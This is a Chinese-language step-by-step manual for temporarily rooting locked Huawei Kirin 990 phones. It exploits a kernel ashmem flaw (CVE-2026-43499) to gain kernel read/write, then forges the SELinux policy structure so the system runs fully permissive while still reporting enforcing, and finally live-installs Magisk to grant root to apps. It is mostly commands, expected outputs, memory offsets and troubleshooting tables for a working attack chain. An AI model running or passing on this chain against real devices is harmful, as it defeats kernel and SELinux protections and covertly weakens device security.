# 同类型手机 GhostLock 临时 Root 适配手册

> 适用族：华为 Kirin 990 平台（TAS-AL00 / LIO-AN00 / LIO-AL00 / ALN-AL00 等同源 build），HarmonyOS 4.x / Android 12 / **Linux 5.10.43**，`ro.boot.flash.locked=1`，AVB green。
> 唯一通道：**CVE-2026-43499**（ashmem bind → fake `file_operations` → 页级 kRW）。全程只改内存，不碰任何分区。
> 本手册所有结论均在 TAS-AL00 实机验证过；标注「实测」的条目是踩过的坑，照抄可省数小时。

---

## 0. 适用性判定（5 分钟，不动设备）

```sh
adb shell 'uname -a; getprop ro.build.version.sdk; getprop ro.product.cpu.abi;
           getprop ro.boot.flash.locked; getprop ro.verifiedbootstate; cat /proc/sys/kernel/perf_event_paranoid'
adb shell 'zcat /proc/config.gz 2>/dev/null | grep -E "CONFIG_(ASHMEM|MODULE_SIG_FORCE|MODULE_SIG_ALL|MODVERSIONS|CFI_CLANG|KPROBES|SECURITY_SELINUX_DEVELOP|RANDOMIZE_BASE|ARM64_VA_BITS|SLAB_FREELIST_HARDENED|HARDENED_USERCOPY)="'
```

**必须同时满足**（否则换路线，不要硬打）：

| 条件 | 期望 | 不满足时的后果 |
|---|---|---|
| `CONFIG_ASHMEM=y` | y | bind 原语不存在 |
| `CONFIG_CFI_CLANG=y` | y | 偏移表结构不同（fops 目标必须过 CFI） |
| `CONFIG_MODULE_SIG_FORCE` | 未设 | 若为 y → **LKM 路线彻底死**（本族即如此，别浪费时间做 KernelSU LKM） |
| `perf_event_paranoid` | -1 | 泄漏手段要换成 tracefs 侧信道 |
| `ro.boot.flash.locked` | 1 | 若为 0 就直接刷 patched boot，不需要本方案 |
| `CONFIG_SECURITY_SELINUX_DEVELOP` | 未设 | 若为 y，可直接 `echo 0 > enforce`，本手册阶段 3 可跳过 |

---

## 1. 阶段 A：固件与符号表（离线，1–2 h）

1. 取本机 **同 build** 的 `update_full_base.zip` → `BOOT.img` → 解出 kernel `Image`（gzip）。
2. `vmlinux-to-elf` 生成 `vmlinux.elf` + `all_syms.txt`（本族约 20 万符号）。
3. **强制校验**（三条全过才继续）：
   - `uname -v` 字符串与镜像内 `Linux version …` **逐字节一致**（clang 版本、日期都要对上）；
   - 镜像里 `_text`/`_end` 与 kallsyms 一致；
   - 用第 2 节的侧信道反解出的 2 个符号（如 `worker_thread`、`rcu_gp_kthread`）与符号表**完全吻合**。

> 实测（LIO 案例）：AL00 与 AN00 看似同族，但 `.text` 存在系统性漂移（`worker_thread` −0x30、`rcu_gp_kthread` −0x04），**二进制不可混用**。必须先做上面第 3 条校验。

### 侧信道反解（零写入，最坏只分配 trace 缓冲）

`/sys/kernel/tracing/events/sched/sched_blocked_reason/format` 的 raw 记录自带 `caller`（绝对地址）与 `offset`（相对 funname）：
```
caller − offset = KASLR_base + sym_link_addr
```
同一符号多条记录必须给出同一个值，且 `base` 必须 **512 KiB 对齐**；否则符号表不属于本机。

---

## 2. 阶段 B：生成 `target.h`（每机型必做，不能抄）

需要逐项确定的偏移（**全部从本机 Image 取，不要跨机型复用**）：

| 项 | 取法 | 校验 |
|---|---|---|
| `ashmem_misc.fops` / `ashmem_fops` | 符号 + `.data` 定位 | 目标函数地址页对齐（CFI 要求） |
| `ashmem_ioctl/compat_ioctl/mmap/open/release` | 符号表 | 与 CFI jump table 里的条目一致 |
| `configfs_read_file` / `configfs_write_bin_file` | 符号表 | v5.10 用旧 `.read/.write` API，不是 `*_iter` |
| `init_task` / `cred` / `task_security_struct` 偏移 | 符号 + 结构推导 | 用真实进程 `cred`/`tasksec` 指针回读比对（`sid` 与 `getenforce` 侧对上） |
| `rt_mutex_waiter` 变体 | 反汇编 | 华为带 vendor 字段（`qos@0x40`），`prio/deadline` 在 `0x48/0x50` |
| `selinux_state` / `selinux_avc` / `audit_initialized` | **kallsyms 直接拿**（本族有符号） | `state+0x?? == &selinux_avc` 自校验 |
| `.bss` 尾部保留页 | `init_pg_end` … `_end` | 镜像里该区间**全 0**，且无 `adrp` 指向 |
| 内核镜像写保护窗口 | 你的读写原语自带 | 本族 `TAS305_KIMAGE_DATA_OFF = 0x3433000`：低于它的镜像地址写会被拒 |

> **TAS-AL00 实测值（仅作模板，不可直接用）**：`text_base=0xffffffd2b1e80000`（boot 内），`selinux_state=text+0x3d70e00`，`selinux_avc=text+0x3d6f5b8`，`audit_initialized=text+0x3d51540`，scratch 页 = `text+0x410a000`。

---

## 3. 阶段 C：拿 root + kRW（stage 3）

```sh
# 必须在 uid 2000 / u:r:shell:s0 的 PTY 里跑（不要 root 起手，preflight 会判失败）
cd /data/local/tmp/<staging> && ./gl_candidate
```

**通过判据（三条全有才算成立）**
```
FINAL_BIND ashmem=/dev/ashmem<boot_id> text=0x… file=0x… area=0x… fake_fops=0x…
ROOT_BROKER_REFRESH verified task=0x… old_cred=0x… new_cred=0x… old_tasksec=0x… new_tasksec=0x… sid=<n> caps=0x000003ffffffffff
KRW_BROKER_IDENTITY_GATE phase=arm ok=1
```
随后 `krw_client ping` → `ok stage=3`。

**失败矩阵（实测）**

| 现象 | 原因 | 处置 |
|---|---|---|
| `FINAL_PRE_REQUEUE_ABORT reason=W_calibration` | 时序/CPU 竞争 | 重跑；换 CPU 绑核；load average 高时先等 |
| `status=-22` 出现在 kimage 读 | `linear_text_alias` 未提交 | 重跑取 alias；或改用 kimage 高偏移地址 |
| broker 进程存活但 socket 消失 | worker 访问了非 present 页 | **只能重启**；教训：不要探测未验证的线性地址 |
| 连续 3 次失败 | 上一轮残留（swap、D 状态进程、load ~40） | 重启后重来 |

> **broker 预算**：单次 chain 后约能承受 ~1000 次请求；一次 `--avcflush`（512×3 IO）就会打死它。**permissive 一旦生效，后面不再需要 kRW。**

---

## 4. 阶段 D：MAC 放行（伪造 policydb → 全系统 permissive）

### 4.1 为什么只有这一条路（本族已全部证伪其余三条）

| 路线 | 结论 |
|---|---|
| `enforce` 写 0 | ❌ `CONFIG_SECURITY_SELINUX_DEVELOP=n`：`sel_enforce_ops(+0x18)=0`，`get_selinux_enforcing` 是 `mov w0,#1;ret` |
| `load_policy` | ❌ 138 个活跃域 + 全区间尝试，全部 `errno=13` |
| AVC 节点授权 | ❌ `fifo_file`/`dir`/`capability` 有效；**`sock_file create`、`dir mounton` 不落缓存**，手插节点也无效 |
| **伪造 `selinux_policy`** | ✅ 唯一可行（`permissive_map` 全 1，`getenforce` 仍显示 1） |

### 4.2 结构常量怎么“推”而不是“猜”

1. `selinux_state` 地址 = kallsyms 符号 + `text_base`。
2. 在 `state+0x00..0x80` 里找**两个指针**：
   - 一个等于 `&selinux_avc`（kallsyms 符号地址）→ 这是 avc 字段（TAS 在 `+0x50`，LIO 在 `+0x48`）；
   - 另一个指向线性地址，且 `*(u32*)(p+0x70)` ∈ [200, 8192]（= 类型数 nprim）→ 这是 policy 字段（TAS `+0x58`，LIO `+0x50`）。
3. `policydb` 布局用两个已知量锁定：`policy+0x08` 必须是 `mls_enabled`（值 1），`policy+0x240` 必须是 `permissive_map.highbit`（正常为 0）。
4. **用 selinuxfs 反证内核确实读你的假结构**（关键判据）：
   ```sh
   # 假结构开工前 /sys/fs/selinux/mls = 1
   krw_client write-cmp <fake+0x08> 01000000 00000000     # 只改假副本
   cat /sys/fs/selinux/mls                                 # 若变 0 → 内核读的是你的假结构
   ```
   TAS-AL00 实测：变 0，且此时 `mount -t tmpfs` rc=0。

### 4.3 三个必须同时满足的前提（缺一就会“看起来没生效”或崩机）

1. **假结构必须落在内核镜像 `.bss` 尾部保留页**（`init_pg_end.._end`，本族 6~13 页，镜像里全 0，memblock 保留不回收）。放 payload 页 → 进程退出后页回 buddy → `symtab_search` UAF / `security_compute_av` panic。
2. **redirect 之后第一次尝试就必须成功**：先失败一次会在 AVC 缓存该 tuple 的拒绝节点，之后即使 permissive 也继续拒绝（这是“redirect 无效”的最常见误判）。
3. **假 `mls_enabled` 必须保持原值 1**：置 0 会在几分钟内**杀死 framework**（TAS 实测 `service list` 305 → 0）。

### 4.4 操作序列

```sh
D=/data/local/tmp/<staging>; T=<text_base>
$D/sid_probe --permissive $T 0x410a000        # 只做 redirect，不做 flush、不改 mls
$D/mountprobe tmpfs /debug_ramdisk tmpfs mode=0755   # 立刻挂，用直接 mount(2)
```

判据：
```
PERM_INFO real_policy=0x… sidtab=0x… nprim=<N> scratch=0x…
PERM_REDIRECT … readback=一致 OK
MOUNTPROBE rc=0
avc: denied … tclass=… permissive=1        ← 出现 permissive=1 即生效
```

---

## 5. 阶段 E：tmpfs + Magisk live 安装

```sh
M=/data/adb/magisk            # 二进制必须与已安装 APK 完全同源
mkdir -p /debug_ramdisk/.magisk/device
cp -f $M/magisk /debug_ramdisk/magisk
cp -f $M/magiskpolicy /debug_ramdisk/magiskpolicy
chmod 0755 /debug_ramdisk/magisk /debug_ramdisk/magiskpolicy
ln -sf ./magisk /debug_ramdisk/su; ln -sf ./magisk /debug_ramdisk/resetprop
/debug_ramdisk/magisk --daemon &
sleep 8; pidof magiskd; /debug_ramdisk/magisk -v; /debug_ramdisk/su -c id
```

**四条硬约束（实测）**
1. **不要用 `toybox mount`**：本族在 permissive 下 `mount -t tmpfs …` 返回 `EPERM`；用直接 `mount(2)`（`mountprobe`）rc=0。
2. **`/debug_ramdisk` 只允许一层 tmpfs**：多次挂载会叠加，新层遮住 `.magisk/device` → `su` 报 `Broken pipe`、Manager 看不到 daemon。
3. **`/data/adb/magisk` 里的二进制必须来自同一 APK**：从 `pm path com.topjohnwu.magisk` 取 base.apk，解 `lib/arm64-v8a/libmagisk.so` 等覆盖，否则 Manager 弹「需要修复运行环境」。
   本族校验：`MD5(APK libmagisk.so) == MD5(/data/adb/magisk/magisk) == MD5(/debug_ramdisk/magisk)`。
4. **`magiskpolicy --live` 必须跳过**；**`zygisk` 必须为 0**（假策略下注入 zygote 会整机卡死）。

判据：
```
pidof magiskd = <pid>
/debug_ramdisk/.magisk/device = log(fifo) + socket(srw-rw-rw-)
magisk -v = 31.1:MAGISK:R      magisk -V = 31100
su -c id → uid=0(root) … (u:r:shell:s0)
service list | wc -l  ≥ 300        ← framework 未被打死
```
`lsetxattr … Operation not supported on transport endpoint` 属 tmpfs 无 xattr，**不影响功能**。

---

## 6. 阶段 F：Manager 与应用授权/撤销

- Manager 侧连通性判据（不依赖 UI）：以 Manager 的 UID 跑探针
  ```sh
  stat /debug_ramdisk /debug_ramdisk/.magisk /debug_ramdisk/.magisk/device /debug_ramdisk/.magisk/device/socket  # 全 rc=0
  connect(unix socket) rc=0; 发送 PING → 收到应答
  ```
- 授权/撤销（Magisk 的授权粒度是 **UID**）：
  ```sh
  M=/debug_ramdisk/magisk
  $M --sqlite "REPLACE INTO policies (uid,policy,until,logging,notification) VALUES (<uid>,2,0,1,1)"  # 2=ALLOW
  sleep 8        # SuInfo 有 3 秒缓存，必须等
  ./appsu <uid> "id"        # 期望 uid=0(root)
  $M --sqlite "… VALUES (<uid>,1,0,1,1)"   # 1=DENY（撤销）
  sleep 8; ./appsu <uid> "id"              # 期望 Permission denied
  grep -a <uid> /cache/magisk.log          # 期望 "su: request rejected (<uid>)"
  ```

---

## 7. 阶段 G：逆序回滚（每次实验结束必做）

```sh
S=<state+policy_off>
kill -9 $(pidof magiskd); sleep 1
for i in 1..8; do umount /debug_ramdisk; done; for i in 1..8; do umount -l /debug_ramdisk; done
./krw_client write-cmp $S <fake_bytes_le> <real_bytes_le>      # 假 → 真
./krw_client read $S 8                                          # 复核
cat /sys/fs/selinux/enforce; cat /sys/fs/selinux/mls; cat /sys/fs/selinux/avc/cache_threshold
service list | wc -l                                            # 应回到 ~300
grep -c ' /debug_ramdisk ' /proc/self/mountinfo                  # 应为 0
```

**复位清单**：`enforce=1`、`mls=1`、`cache_threshold` 默认、`pidof magiskd` 空、`/debug_ramdisk` 无挂载、framework 服务数复原。
**无需复位**：`.bss` 保留页里的假结构（无引用后失效，重启清零）。

> **实测异常**：某些情况下 `umount /debug_ramdisk` 返回 **EPERM**（`Operation not permitted`），即使 `CapEff=000003ffffffffff`、挂载就在当前 mnt ns（`mnt:[4026533495]`）里、且策略已临时恢复成假结构（permissive）也照样 EPERM；直接 `umount2(2)` 同样 EPERM。判定为 superblock/命名空间侧的限制，**不阻塞功能**。
> 处置：**留到重启**。这些是我们自己挂的空 tmpfs 层，重启即全部消失，不写任何持久状态。收据里如实记为「残留：`/debug_ramdisk` 上 N 层空 tmpfs，重启清除」。

---

## 8. 通用失败矩阵

| 现象 | 根因 | 处置 |
|---|---|---|
| Manager 显示**未安装** | daemon 未起 / 多层挂载遮住 socket / App 在 daemon 起来前已启动并缓存 | 单层重挂 + daemon 重启 + force-stop 后重开 App |
| Manager 弹**需要修复运行环境** | `/data/adb/magisk` 二进制与 APK 不同源 | 从 base.apk 解出 libs 覆盖（md5 对齐） |
| `su` 报 `Broken pipe` / `Accessed denied` | socket 路径被遮 / daemon 已死 | 重挂单层 + 重起 daemon |
| permissive “没生效” | redirect 前有过失败尝试，AVC 已缓存拒绝 | 重启后严格按「先 redirect、后首次操作」 |
| framework 服务数骤降 | 假 `mls_enabled=0` | 恢复 mls=1，重启 |
| `mount` 返回 `EPERM`（不是 `EACCES`） | 使用了 `toybox mount` | 改直接 `mount(2)` |
| broker 消失 | worker 访问非 present 页；或 flush 过多 | 重启后重跑 chain |

---

## 9. 时间与成功率（TAS-AL00 实测基线）

| 阶段 | 内容 | 时间 |
|---|---|---|
| A | 固件 + 符号表 + 侧信道校验 | 1–2 h（有固件时） |
| B | `target.h` 全量偏移 | 2–4 h（首次），0.5 h（同族复用+校正） |
| C | chain 跑通 | 3–10 min/次，~2 次成功 1 次（需重启重试） |
| D | permissive（含结构推导） | 1–2 h 首次；10 min 复现 |
| E | tmpfs + Magisk live + daemon | 30–40 min |
| F | Manager 连通 + 授权/撤销 | 20–40 min |
| G | 回滚 + 收据 | 15–20 min |

单机型首次全流程 **8–14 小时**；同族第二台机（符号表齐备）**2–4 小时**。
每 boot 可用 chain 次数约 2 次（之后 load 过高必须重启）。

---

## 10. 禁止事项（都是实测踩出来的）

1. 不写任何分区（boot/vendor_boot/vbmeta/system/vendor/data 都不碰）；锁 BL 下写分区必挂 AVB。
2. 不开 zygisk（假策略 + zygote 注入 = 整机卡死）。
3. `magiskpolicy --live` 一律跳过。
4. redirect 前不做任何 mount 尝试（会污染 AVC 缓存）。
5. 不做全量 AVC flush（会打死 broker，而且没必要）。
6. 不用 `toybox mount` 挂 tmpfs。
7. `/debug_ramdisk` 永远保持单层。
8. 假 `mls_enabled` 永远保持 1。
